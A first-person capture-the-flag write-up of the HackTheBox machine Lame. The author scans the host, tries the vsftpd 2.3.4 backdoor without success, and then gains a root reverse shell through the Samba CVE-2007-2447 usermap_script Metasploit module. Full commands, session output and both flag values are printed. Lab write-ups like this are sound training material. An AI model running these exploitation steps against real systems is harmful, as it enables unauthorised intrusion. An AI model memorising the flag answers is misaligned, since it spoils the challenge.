# <div align="center">[Lame - HackTheBox writeup](https://app.hackthebox.com/machines/Lame)</div>

<div align="center">I enumerated an outdated Samba service and used the CVE-2007-2447 username map script command injection to land a shell as root straight away, then grabbed both flags.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Lame" width="300" /></p>

## Introduction

Lame is one of the oldest and simplest boxes on the platform, and it is a great reminder that old software is often all you need. The host exposes **vsftpd 2.3.4**, **OpenSSH**, and **Samba 3.0.20**. The vsftpd backdoor looks tempting but is a dead end here, so I went after Samba instead. The **username map script** feature in this version of Samba is vulnerable to **CVE-2007-2447**, which lets me inject shell commands through the username field during authentication. Because smbd runs as root, that command injection drops me directly into a root shell, no privilege escalation required.

## Enumeration

I started with a full service scan to see what the host was running.

```
hack@box:~Lame$ nmap -sV -A -Pn -sC 10.10.10.3
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-09 01:56 IST
Nmap scan report for 10.10.10.3
Host is up (0.12s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 10.10.14.175
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey: 
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name: 
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2024-08-08T16:18:39-04:00
|_clock-skew: mean: 1h51m29s, deviation: 2h49m44s, median: -8m32s
| smb-security-mode: 
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
|_smb2-time: Protocol negotiation failed (SMB2)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 61.56 seconds
```

So there are four open ports:

* 21/tcp  open  ftp         vsftpd 2.3.4
* 22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
* 139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
* 445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)

## FTP

Since anonymous login is allowed, I logged in to see if there was anything useful on the FTP server.

```
hack@box:~Lame$ ftp 10.10.10.3
Connected to 10.10.10.3.
220 (vsFTPd 2.3.4)
Name (10.10.10.3:death): anonymous          
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -la
229 Entering Extended Passive Mode (|||41076|).
150 Here comes the directory listing.
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 .
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 ..
226 Directory send OK.
ftp> 
```

Login worked but the directory is empty, so there is nothing to pull from here.

The vsftpd 2.3.4 version has a well known backdoor, so I tried the Metasploit module for it.

```
hack@box:~Lame$ msfconsole -q
msf6 > search VSFTPd 2.3.4

Matching Modules
================

   #  Name                                  Disclosure Date  Rank       Check  Description
   -  ----                                  ---------------  ----       -----  -----------
   0  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  No     VSFTPD v2.3.4 Backdoor Command Execution

msf6 > use 0
[*] Using configured payload cmd/unix/interact
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOST 10.10.10.3
RHOST => 10.10.10.3
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run

[*] 10.10.10.3:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 10.10.10.3:21 - USER: 331 Please specify the password.
[*] Exploit completed, but no session was created.
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > 
```

The backdoor did not fire, so this path is dead. I moved on to Samba.

## Foothold: Samba CVE-2007-2447

Samba 3.0.20 is vulnerable to CVE-2007-2447, the "username map script" command injection. When the `username map script` option is enabled in smb.conf, Samba passes the supplied username to a shell without sanitising it, so shell metacharacters in the username get executed. Metasploit has a module for this.

```
hack@box:~Lame$ msfconsole -q
msf6 > search CVE 2007-2447

Matching Modules
================

   #  Name                                Disclosure Date  Rank       Check  Description
   -  ----                                ---------------  ----       -----  -----------
   0  exploit/multi/samba/usermap_script  2007-05-14       excellent  No     Samba "username map script" Command Execution

msf6 > use 0
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf6 exploit(multi/samba/usermap_script) > set RHOST 10.10.10.3
RHOST => 10.10.10.3
msf6 exploit(multi/samba/usermap_script) > set LHOST 10.10.14.175
LHOST => 10.10.14.175
msf6 exploit(multi/samba/usermap_script) > 
```

With the target and my listener set, I ran it.

```
msf6 exploit(multi/samba/usermap_script) > run

[*] Started reverse TCP handler on 10.10.14.175:4444 
[*] Command shell session 1 opened (10.10.14.175:4444 -> 10.10.10.3:46212) at 2024-08-09 02:44:54 +0530
```

I got a session back. The shell is raw, so I upgraded it to a proper TTY.

```
python -c 'import pty; pty.spawn("/bin/bash")'
root@lame:/# 
```

Because smbd runs as root, the injected command runs as root too, so I already have the highest privileges on the box.

## Flags

With a root shell, the root flag is straightforward.

```
root@lame:/# cat /root/root.txt
cat /root/root.txt
b021c9a53a054900abcecf87e74be2f6
root@lame:/# 
```

For the user flag I searched the filesystem for it.

```
root@lame:/# find / -type f -name user*.txt 2> /dev/null
find / -type f -name user*.txt 2> /dev/null
/home/makis/user.txt
root@lame:/# 
```

Then read it.

```
root@lame:/# cat /home/makis/user.txt
cat /home/makis/user.txt
ac97c7c414c770a5783e5126fa9cf77b
root@lame:/# 
```

## Notes on the vsftpd backdoor

It is worth understanding why the vsftpd 2.3.4 backdoor failed. When the backdoor is triggered, vsftpd starts listening on port 6200 and hands out a root shell on connection. On Lame a firewall blocks access to that port, so even though the backdoor code is present and the port opens internally, the inbound connection to 6200 never gets through. That is why the Metasploit module reports success on the trigger but never gets a session, and it is the reason the Samba path is the intended way onto the box.
